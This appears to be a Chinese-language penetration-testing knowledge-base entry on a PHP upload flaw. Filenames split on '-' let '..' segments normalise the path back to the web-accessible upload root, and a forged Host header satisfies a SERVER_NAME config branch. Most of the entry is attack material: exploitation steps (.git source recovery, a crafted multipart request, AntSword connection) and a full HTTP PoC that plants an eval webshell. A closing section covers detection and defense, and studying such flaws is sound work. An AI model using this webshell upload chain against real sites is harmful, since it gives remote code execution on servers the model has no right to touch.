---
id: web-generic-file-upload-filename-segment-dotdot-upload-root
title: 上传路径由文件名按 '-' 分段拼接：用 '..' 段值让目录归一化回上传根写 webshell，Host 头满足 SERVER_NAME 配置分支
type: scenario
domain: web
path: web/generic/file-upload
technique: filename-segment-dotdot-path-normalization-upload-root
tags:
- file-upload
- path-traversal
- php
- webshell
- host-header
- code-audit
- source-leak
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1227
  verified_at: '2026-12-14T07:17:48+08:00'
  notes: 已对照原文全文与10张图片核对；图06确认explode按横线分段与floor除法目录公式及move_uploaded_file拼接，图08确认switch SERVER_NAME定义PATH_ROOT，图09文件名..-..-a.php上传返回1，图10蚁剑浏览t/files/pa见..-..-a.php共29字节；已修正re_name拼接示例与Not a directory告警归属；未在本机复跑
url: /docs/web/generic/file-upload/web-generic-file-upload-filename-segment-dotdot-upload-root/
draft: false
kb_aliases:
- 文件名分段路径拼接
- explode('-') 上传路径
- .. 作为路径段
- 上传根目录落地
- SERVER_NAME 配置分支 Host 头
- 多级版本目录归一化绕过
---

## 一句话结论

上传接口把 `$_FILES['snapshot']['name']` 按 `-` 拆成 brd_id / prj_id / fname 三段，用前两段拼出"版本号/项目/版本号/板卡"多级目录后再 `move_uploaded_file`；提交文件名 `..-..-a.php` 使前两段都是 `..`，路径串里的 `/1000/../1000/..` 归一化回上传根，文件以字面名 `..-..-a.php` 落在 Web 可访问的 `files/pa/` 目录，内容是 `<?php @eval($_POST['cmd']);?>` 时即成为可执行 webshell；若迁移后的 config 用 `switch($_SERVER['SERVER_NAME'])` 定义 `PATH_*` 常量，还需把 Host 头伪造成白名单域名才能让上传成功。

## 原理

- **代码形态**：上传处理先把文件名按 `-` 分段：
  ```php
  $arr = explode('-', $fname);
  $brd_id = $arr[0]; $prj_id = $arr[1]; $fname = $arr[2];
  $prjs_dir = PATH_UPL_PA . '/' . floor(($prj_id/1000)+1).'000';
  $prj_dir  = $prjs_dir . '/' . $prj_id;
  $brds_dir = $prj_dir . '/' . floor(($brd_id/1000)+1).'000';
  $brd_dir  = $brds_dir . '/' . $brd_id;
  $re_name  = $brd_dir . '/' . $brd_id.'-'.$prj_id.'-'.$fname;
  move_uploaded_file($_FILES['snapshot']['tmp_name'], $re_name);
  ```
  正常文件名形如 `0-0-a.jpg`，落到 `PATH_UPL_PA/1000/0/1000/0/0-0-a.jpg`。
- **为什么 `..-..-a.php` 能把文件放回上传根**：前两段取 `..` 时，字符串变成 `PATH_UPL_PA/1000/..`、`PATH_UPL_PA/1000/../1000`、`PATH_UPL_PA/1000/../1000/..`；`..` 是合法路径段，操作系统的路径归一化把 `/1000/..` 消掉，`$brd_dir` 实际指回 `PATH_UPL_PA`。最终 `$re_name = PATH_UPL_PA . '/' . '..-..-a.php'` 即 `PATH_UPL_PA/..-..-a.php`——三段只是用 `-` 重新拼成文件名，`..-..-a.php` 是合法文件名，不是路径分隔符。于是攻击者用文件名同时控制了"落盘目录层级"和"最终文件名"。
- **为什么需要伪造 Host**：迁移到 Linux 后的 config.php 用 `switch($_SERVER['SERVER_NAME'])` 只在白名单域名（如 `beauty.example.net`）下 `define('PATH_ROOT', ...)`、`define('PATH_UPL_PA', ...)`。按 `IP:port` 访问时 `SERVER_NAME` 是 IP，不命中 case，`PATH_ROOT`/`PATH_UPL_PA` 未定义，上传路径失效（响应 `2` 表示失败；原文首次用 `0-0-a.jpg` 尝试时，因迁移遗留的 Windows 绝对路径配置出现 `mkdir(): Not a directory` 警告）；HTTP 请求的 Host 头可被客户端任意指定，改成白名单域名后常量正常定义，上传返回 `1` 成功。
- **为什么能执行**：上传根 `files/pa` 位于站点目录（如 `/data/sites/<domain>/t/files/pa`）且由 Web 直接提供访问，`.php` 后缀不被校验（前端校验/无后缀检查），文件被 PHP 解析。原文图 10 显示蚁剑已连接并浏览该目录，`..-..-a.php`（29 字节，即 `<?php @eval($_POST['cmd']);?>`）存在，证明落盘位置可执行。
- **与经典 `../` 穿越的区别**：在 Linux 上 `../` 作为文件名会被截断/无效（且不能跳过不存在的目录），直接把 `../` 拼进路径走不通；本手法是把 `..` 塞进"被当作目录名使用的文件名分段"里，借路径归一化回退层级，而不是在文件名里写字面 `../`。

## 触发条件

- 上传接口把文件名（或其分段）当作路径组件参与目录/文件名拼接，未过滤 `..`、未做 basename 归一化。
- 上传根目录位于 Web 可访问路径且允许执行脚本（或可结合其它解析漏洞）。
- 认证/接口可用（本例先用注入拿到的口令登录后台，再直接请求 `api.php`）。
- 若 config 等配置按 `$_SERVER['SERVER_NAME']`/Host 分支定义路径常量，需能伪造 Host 命中白名单（或已知真实域名）。
- 源码可通过 .git 泄露/审计获得，便于确认分段规则与目录公式。

## 利用步骤

1. 通过 `.git` 泄露还原源码（不同工具还原结果不同；GitHack 缺文件时用 GitTools 恢复全部 commit 找最新 `api.php`/`config.php`），确认上传参数名、文件名分段规则与目录公式。
2. 观察 config 的 Host 分支：确认 `PATH_*` 只在特定 `SERVER_NAME` 下定义，按 IP 访问会失败。
3. 构造 multipart 请求：文件名用 `..-..-a.php`（前两段 `..`，第三段 webshell 名），内容 `<?php @eval($_POST['cmd']);?>`，同时带正确的登录账号参数。
4. 把 Host 头改为白名单域名（解析到目标 IP 可用 `Host:` 直接指定），发送请求；响应 `1` 表示 `move_uploaded_file` 成功。
5. 访问 `http(s)://<域名>/t/files/pa/..-..-a.php`，用蚁剑/冰蝎或直接 POST `cmd=...` 连接。
6. 若目标目录不可执行或上传根不在 Web 路径，改用其它后缀/解析组合或换上传点。

## PoC

```http
POST /admin/api.php HTTP/1.1
Host: beauty.example.net
Cookie: PHPSESSID=<sess>
Content-Type: multipart/form-data; boundary=----b

------b
Content-Disposition: form-data; name="snapshot"; filename="..-..-a.php"
Content-Type: image/jpeg

<?php @eval($_POST['cmd']);?>
------b
Content-Disposition: form-data; name="login_account"

<user>
------b
Content-Disposition: form-data; name="login_password"

<pass>
------b--
```

```text
响应：1                # move_uploaded_file 成功
落盘：/data/sites/<domain>/t/files/pa/..-..-a.php   # 目录中的 1000/../1000/.. 已归一化
```

## 变体与关联

- **段值归一化**：任何"文件名分段 → 目录组件"的拼接都可用 `..`（或编码/等价的路径段）把落点拉回上层目录；若代码用 `floor()` 等把非数字段转 0，不影响 `..` 段的归一化效果。
- **Host 分支**：`switch($_SERVER['SERVER_NAME'])`、按域名定义路径/开关的写法在迁移/多站点部署中常见；请求 Host 可控时直接伪造即可，不需要真实 DNS 解析。
- **关联**：`[[web-generic-file-upload-projectkey-path-traversal-jsp-webshell]]`（文件名/路径参数穿越上传 webshell）、`[[pentest-recon-git-directory-exposure-source-recovery]]`（.git 泄露恢复源码找上传接口）。
- **边界**：文件名经过 `basename()`/白名单后缀/随机重命名、上传目录不可执行、Host 被前置代理固定或校验、config 不依赖 Host 时，该链需要调整或失效。

## 检测与防御

- 防御：上传文件名只取 `basename()` 并重命名为随机串+白名单后缀；目录路径由服务端映射生成，绝不用文件名分段拼接；`..` 作为路径段一律拒绝并做规范化后校验前缀；上传目录设为不可执行（`php_admin_flag engine off` 或独立域名/对象存储）。
- Host 校验：不要用 `$_SERVER['SERVER_NAME']`（客户端可控）做安全决策；使用 `HTTP_HOST` 白名单校验或服务端配置的固定域名，重要分支不依赖 Host。
- 检测：multipart 文件名含 `..`、`-` 分段异常、`..-..` 等模式；响应出现 `Not a directory`/`mkdir` 警告；上传目录新增可执行文件；Web 进程对上传目录的访问日志中出现对 `..-..-a.php` 一类文件的请求。
- 加固：后台接口加 CSRF 与鉴权；源码仓库（.git）不部署到 Web 根目录。
